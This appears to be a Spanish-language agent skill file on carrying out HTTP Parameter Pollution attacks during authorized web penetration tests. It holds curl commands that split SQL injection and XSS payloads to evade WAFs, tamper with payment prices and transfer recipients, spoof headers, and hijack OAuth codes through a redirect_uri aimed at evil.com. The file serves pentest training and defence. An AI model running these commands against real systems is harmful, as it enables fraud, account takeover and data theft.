---
name: realizacion-ataque-contaminacion-parametros-http
description: Ejecuta ataques de HTTP Parameter Pollution que inyectan parámetros duplicados
  en solicitudes para omitir la validación de entrada, reglas de WAF y otros controles
  de seguridad cuando los sistemas de front-end y back-end analizan parámetros duplicados
  de forma diferente. Úsalo durante pruebas de penetración de aplicaciones web para
  comprobar inconsistencias en el análisis de parámetros o la omisión de WAF/validación.
domain: cybersecurity
subdomain: web-application-security
tags:
- http-parameter-pollution
- hpp
- evasion-de-waf
- validacion-de-entrada
- seguridad-web
- inyeccion-de-parametros
- analisis-del-servidor
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Realización de Ataque de HTTP Parameter Pollution

## Cuándo Usar
- Al probar aplicaciones web en busca de vulnerabilidades de omisión de validación de entrada
- Durante pruebas de evasión de WAF para dividir cargas útiles de ataque entre parámetros duplicados
- Al evaluar cómo manejan diferentes pilas tecnológicas los parámetros HTTP duplicados
- Durante pruebas de seguridad de API para identificar problemas de precedencia de parámetros
- Al probar flujos de OAuth o procesamiento de pagos en busca de manipulación de parámetros

## Requisitos Previos
- Burp Suite Professional con los módulos Intruder y Repeater
- Comprensión del protocolo HTTP y del análisis de cadenas de consulta
- Conocimiento de las diferencias en el manejo de parámetros del lado del servidor (primero, último, arreglo, concatenado)
- `curl` o `httpie` para la elaboración manual de parámetros
- Identificación de la pila tecnológica de la aplicación objetivo (Apache, IIS, Tomcat, Node.js, etc.)

> **Aviso Legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de tu propiedad o para los que no tengas permiso por escrito para probar es ilegal y puede infringir las leyes sobre delitos informáticos.

## Flujo de Trabajo

### Paso 1 — Identificar el Comportamiento de Manejo de Parámetros
```bash
# Test how the server handles duplicate parameters
# Different servers process duplicates differently:
# Apache/PHP: Last parameter value
# ASP.NET/IIS: All values concatenated with comma
# JSP/Tomcat: First parameter value
# Node.js/Express: Array of values
# Python/Flask: First parameter value

curl -v "http://target.com/search?q=first&q=second"
# Observe which value the application uses in the response

# Test POST body duplicate parameters
curl -X POST http://target.com/api/action \
  -d "amount=100&amount=1"
```

### Paso 2 — Realizar HPP del Lado del Servidor
```bash
# Bypass input validation by splitting payload
# Original blocked payload: id=1 OR 1=1
curl "http://target.com/api/user?id=1%20OR%201%3D1"  # Blocked by WAF

# HPP bypass: split across duplicate parameters
curl "http://target.com/api/user?id=1%20OR&id=1%3D1"  # May bypass WAF

# Parameter pollution in POST body
curl -X POST http://target.com/transfer \
  -d "to_account=victim&amount=100&to_account=attacker"

# Override security-critical parameters
curl -X POST http://target.com/api/payment \
  -d "price=99.99&currency=USD&price=0.01"
```

### Paso 3 — Realizar HPP del Lado del Cliente
```bash
# Client-side HPP via URL manipulation
# If application reflects parameters in links:
# Original: http://target.com/page?param=value
# Inject:   http://target.com/page?param=value%26injected_param=evil_value

# Social sharing URL manipulation
curl "http://target.com/share?url=http://legit.com%26callback=http://evil.com"

# Inject into embedded links
curl "http://target.com/redirect?url=http://trusted.com%26token=stolen_value"
```

### Paso 4 — Omitir Reglas de WAF Usando HPP
```bash
# WAF typically inspects individual parameter values
# Split SQL injection across parameters
curl "http://target.com/search?q=1' UNION&q=SELECT password FROM users--"

# Split XSS payload
curl "http://target.com/search?q=<script>&q=alert(1)</script>"

# URL-encoded HPP bypass
curl "http://target.com/api/data?filter=admin%26role=superadmin"

# HPP in HTTP headers
curl -H "X-Forwarded-For: 127.0.0.1" \
     -H "X-Forwarded-For: attacker-ip" \
     http://target.com/api/admin
```

### Paso 5 — Probar HPP en Flujos de OAuth y Pagos
```bash
# OAuth authorization code HPP
# Inject duplicate redirect_uri to steal authorization code
curl "http://target.com/oauth/authorize?client_id=legit&redirect_uri=https://legit.com/callback&redirect_uri=https://evil.com/steal"

# Payment amount manipulation
curl -X POST http://target.com/api/checkout \
  -d "item=product1&price=100&quantity=1&price=1"

# Coupon code HPP
curl -X POST http://target.com/api/apply-coupon \
  -d "coupon=SAVE10&coupon=SAVE90&coupon=FREE"
```

### Paso 6 — Automatizar Pruebas de HPP
```bash
# Use Burp Intruder with parameter duplication
# In Burp Repeater, manually add duplicate parameters
# Use param-miner Burp extension for automated discovery

# Test with OWASP ZAP HPP scanner
zap-cli quick-scan --self-contained --start-options '-config api.disablekey=true' \
  http://target.com

# Custom testing with Python
python3 hpp_tester.py --url http://target.com/api/action \
  --params "id,role,amount" --method POST
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| HPP del Lado del Servidor | Parámetros duplicados procesados de forma diferente por el backend, provocando omisión de lógica |
| HPP del Lado del Cliente | Parámetros inyectados reflejados en URL/enlaces enviados a otros usuarios |
| Precedencia de Parámetros | Comportamiento del servidor: gana el primero, gana el último, concatenación o arreglo |
| Evasión de WAF | División de cargas útiles de ataque entre parámetros duplicados para evitar la detección |
| Análisis Específico por Tecnología | Diferentes marcos manejan los parámetros duplicados de manera única |
| HPP por Codificación URL | Uso de `%26` (`&` codificado) para inyectar parámetros adicionales dentro de un valor |
| Contaminación de Encabezados | Envío de encabezados HTTP duplicados para explotar la lógica de reenvío o confianza |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Burp Suite | Proxy HTTP para interceptar y duplicar parámetros |
| param-miner | Extensión de Burp para descubrir parámetros ocultos y duplicados |
| OWASP ZAP | Escáner automatizado con capacidades de detección de HPP |
| Arjun | Herramienta de descubrimiento de parámetros HTTP ocultos |
| ffuf | Herramienta de fuzzing para fuerza bruta y prueba de duplicación de parámetros |
| Wfuzz | Fuzzer de aplicaciones web que admite manipulación de parámetros |

## Escenarios Comunes

1. **Evasión de WAF** — Dividir cargas útiles de inyección SQL o XSS entre parámetros duplicados donde el WAF inspecciona los valores individualmente pero el servidor los concatena
2. **Manipulación de Pagos** — Sobrescribir parámetros de precio o cantidad en flujos de pago de comercio electrónico enviando valores de parámetros duplicados
3. **Secuestro de Redirección OAuth** — Inyectar un parámetro `redirect_uri` duplicado para redirigir códigos de autorización a un servidor controlado por el atacante
4. **Omisión de Control de Acceso** — Sobrescribir parámetros de rol o permisos en solicitudes para elevar privilegios o acceder a recursos restringidos
5. **Omisión de Validación de Entrada** — Eludir la validación del lado del cliente o del servidor inyectando parámetros duplicados inesperados

## Formato de Salida

```
## HTTP Parameter Pollution Assessment Report
- **Target**: http://target.com
- **Server Technology**: ASP.NET/IIS (concatenation behavior)
- **Vulnerability**: Server-Side HPP in payment endpoint

### Parameter Handling Matrix
| Technology | Behavior | Tested |
|-----------|----------|--------|
| Apache/PHP | Last value | Yes |
| IIS/ASP.NET | Comma-concatenated | Yes |
| Node.js | Array | Yes |

### Findings
| # | Endpoint | Parameter | Impact | Severity |
|---|----------|-----------|--------|----------|
| 1 | POST /checkout | price | Price manipulation | Critical |
| 2 | GET /oauth/authorize | redirect_uri | Token theft | High |
| 3 | POST /api/search | q | WAF bypass (SQLi) | High |

### Remediation
- Implement strict parameter validation rejecting duplicate parameters
- Use the first occurrence of any parameter and ignore subsequent duplicates
- Apply WAF rules that detect duplicate parameter patterns
- Validate all parameters server-side regardless of client-side checks
```
